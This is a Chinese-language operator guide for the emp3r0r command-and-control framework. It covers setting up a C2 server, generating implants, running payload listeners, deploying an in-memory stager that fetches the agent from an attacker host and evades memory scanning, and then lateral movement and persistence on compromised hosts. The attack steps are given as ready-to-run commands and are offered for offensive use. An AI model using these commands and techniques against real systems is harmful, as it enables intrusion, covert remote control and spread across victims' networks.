# emp3r0r 工作流程

本指南概述了使用 emp3r0r 的典型工作流程，从设置 C2 服务器到管理 agent。

## 1. 启动 C2 服务器

C2 服务器是中心枢纽。使用您的主机详情和操作员信息进行初始化。

```bash
# 启动 C2 服务器
emp3r0r server --c2-hosts 'your.domain.com' --port 12345 --operators 2
```

然后，作为操作员连接：

```bash
emp3r0r client --c2-port 12345 \
    --server-wg-key 'server_wg_pubkey...' \
    --server-wg-ip '10.10.0.1' \
    --operator-wg-ip '10.10.0.2' \
    --operator-wg-key 'operator_wg_private_key...' \
    --c2-host <C2_PUBLIC_IP>
```

> [!NOTE]
> 在开始生成 agent 之前，请考虑在控制台的“可自定义传输 (Customizable Transport)”部分或在 `generate` 期间自定义您的传输路径。

## 2. 生成 Agent

> [!WARNING]
> **严格构建与密钥兼容性**: emp3r0r 运行时兼容性严格要求 **相同的构建版本** 和 **相同的密钥**。由于 TOFU (Trust On First Use) 和验证路由绑定，来源不同或生成批次不同的构建（即使源代码相同）相互之间也是**不兼容的**。
> * 对于同一次操作行动，请始终使用完全相同的 C2 控制台工作目录 (`~/.emp3r0r`) 和构建产物。
> * 请为每个目标都使用同一个服务器实例生成 agent。
> * **单次执行锁定 (TOFU)**: 由于 agent 身份在首次连接时就会被永久绑定，后续简单地再次运行 payload 将会被服务器直接拒绝。如果您需要第二次执行 payload（例如 agent 被杀掉后重连），您必须先使用控制台的 `forget_agent` 命令显式清除其先前在 C2 上的身份。

在控制台生成 agent，并根据需要选择 payload 与传输参数。

```bash
# 在 emp3r0r 控制台
generate --type linux_executable --arch amd64 --cc your.domain.com
```

常用标志：

- `--type`: Payload 类型 (`linux_executable`, `linux_so`, `windows_executable`, `windows_dll`)。
- `--arch`: 目标架构 (`amd64`, `386`, `arm64` 等)。
- `--cc`: C2 地址（必填）。
- `--p2p`、`--direct-c2`、`--peers`: Mesh 模式（网关/静默节点）。
- `--p2p-transport`: Mesh hop 传输（默认 `mtls`，或 `kcp`）。
- 其他：`--proxy`、`--cdn`、`--kcp` 按需组合。

条件 C2 通过 `build config` 控制（`PreflightURL`、`PreflightIntervalMin`、`PreflightIntervalMax`）。

生成的 agent 保存在 `~/.emp3r0r` 工作目录。

## 3. 设置监听器

emp3r0r 提供监听器，通过加密通道提供 payload。有两种类型的监听器：

### 监听器类型

emp3r0r 支持三种监听器协议，均使用 AES 加密和可选压缩：

1. **HTTP AES 压缩** (`http_aes_compressed`): 基于 HTTP 的监听器，使用 AES-128-CTR 加密和 deflate 压缩。由于 HTTP 协议兼容性，推荐用于大多数部署。
2. **TCP AES 压缩** (`tcp_aes_compressed`): 原始 TCP 监听器，使用 AES-128-CTR 加密和 deflate 压缩。比 HTTP 更快但更不隐蔽。
3. **UDP AES 压缩** (`udp_aes_compressed`): 基于 UDP 的监听器，使用 AES-128-CTR 加密和 deflate 压缩。用于需要无连接协议的特定场景。

### 独立监听器 vs Agent 端监听器模块

#### 独立监听器

独立监听器是可以部署在任何系统上的独立二进制文件：

- **用例**：第一阶段访问的初始 payload 投递
- **部署**：在与 C2 服务器分离的基础设施上运行，以获得更好的行动安全性
- **安全性**：隐藏 C2 基础设施；监听器可以是临时的
- **安装**：如果使用 `build.sh --install` 安装，则可用作 `emp3r0r-listener`

**使用示例：**

```bash
# HTTP 监听器（推荐用于初始访问）
emp3r0r-listener --stager /path/to/agent --loader /path/to/loader.bin --port 8080 --key my_secret_key --type http

# TCP 监听器（更快，更不隐蔽）
emp3r0r-listener --stager /path/to/agent --loader /path/to/loader.bin --port 8080 --key my_secret_key --type tcp

# UDP 监听器
emp3r0r-listener --stager /path/to/agent --loader /path/to/loader.bin --port 8080 --key my_secret_key --type udp
```

或手动编译：

```bash
cd core/cmd/listener
go build -o listener
./listener --stager /path/to/agent --loader /path/to/loader.bin --port 8080 --key my_secret_key --type http
```

#### Agent 端监听器模块

监听器模块在目标网络内的已沦陷 agent 上运行：

- **用例**：横向移动和内部 payload 分发
- **部署**：通过控制台在已沦陷主机上激活
- **优势**：绕过缓慢的 C2 连接；以 LAN 速度传递 payload
- **工作流程**：
  1. 将 agent payload 上传到已沦陷主机
  2. 在该主机上激活监听器模块
  3. 构建指向内部监听器的 stager
  4. 部署到其他内部目标

**使用示例：**

在 emp3r0r 控制台中，直接使用模块的字面名称：

```bash
# 选择已沦陷的 agent
target <agent_id>

# 直接运行监听器模块
listener --action start --stager /tmp/agent --loader /tmp/loader.bin --port 8080 --key my_secret_key --type http
```

## 4. 推荐的隐蔽部署：shellcode_stager

对于 Linux 目标，通过内存执行的 **`shellcode_stager`** 是隐蔽性的金标准。

1.  **准备**：在控制台中配置 `shellcode_stager`：
    ```bash
    shellcode_stager --DOWNLOAD_HOST attacker-ip --DOWNLOAD_PORT 8080 --DOWNLOAD_PATH / --DOWNLOAD_KEY my_secret_key --MODULE_PATH "" --DOWNLOADER_MODULE_PATH "" --LISTENER_TYPE HTTP
    ```
2.  **监听器设置**：确保运行匹配的独立监听器（例如 `emp3r0r-listener --type http --port 8080`）。
3.  **部署**：将 stager（可执行文件或 `.so`）传输到目标。
    - **可执行文件**：直接运行：`./stager`
    - **共享对象**：通过 `LD_PRELOAD=./stager.so ls` 加载
4.  **工作原理**：
    - stager 从您的监听器拉取加密的 agent。
    - 它解密并将 agent **直接加载到共享内存**中。
    - stager 管理 agent 的生命周期，支持在空闲时进行**自挂起**和基于 **XOR 的 payload 旋转**，以规避内存扫描。

## 5. 执行与连通性

若在配置中启用了条件 C2，agent 会先进行 preflight 检查，再建立完整 C2 通道。

连接成功后，您将在 `emp3r0r` 控制台中看到通知。

- **独立 agent**

如果您使用的是独立可执行文件：

```bash
chmod +x agent
./agent
```

### 使用 Agent 端监听器进行横向移动

用于内部网络传播：

1. 在已沦陷主机上设置 agent 端监听器（见上面的 **Agent 端监听器模块**）
2. 构建指向内部监听器 IP 的 stager：

```bash
# 在 emp3r0r 控制台
shellcode_stager --DOWNLOAD_HOST attacker-ip --DOWNLOAD_PORT 8080 --DOWNLOAD_PATH / --DOWNLOAD_KEY my_secret_key --MODULE_PATH "" --DOWNLOADER_MODULE_PATH "" --LISTENER_TYPE HTTP
```

3. 将 stager 部署到其他内部目标，它们将从已沦陷主机下载

## 6. 管理 Agent

一旦 agent 运行，它将连接回 C2 服务器。您将在控制台中看到通知。

```bash
# 列出已连接的 agent
ls_targets

# 选择一个 agent 进行交互
target <agent_id>
# 或
target <agent_tag>
```

## 7. 后渗透

选择 agent 后，您可以直接使用模块的字面名称执行任务。

```bash
# 列出可用模块命令
ls_modules

# 直接运行模块
listener --action start --stager /tmp/agent --loader /tmp/loader.bin --port 8080 --key my_secret_key --type http
```

- **内存辅助功能**：
  - 使用 `sysinfo` 快速概览系统。
  - 使用 `mem://` 前缀进行基于内存的加密文件操作（例如 `put --src local_file --dst mem:///secret`）。
- **横向移动**：使用 `listener` 模块在内部提供 stager/payload。
- **持久化**：使用 `get_persistence` 模块。
- **BOF 模块**：使用 **Linux/Windows BOF** 隐蔽地执行小型专用任务。
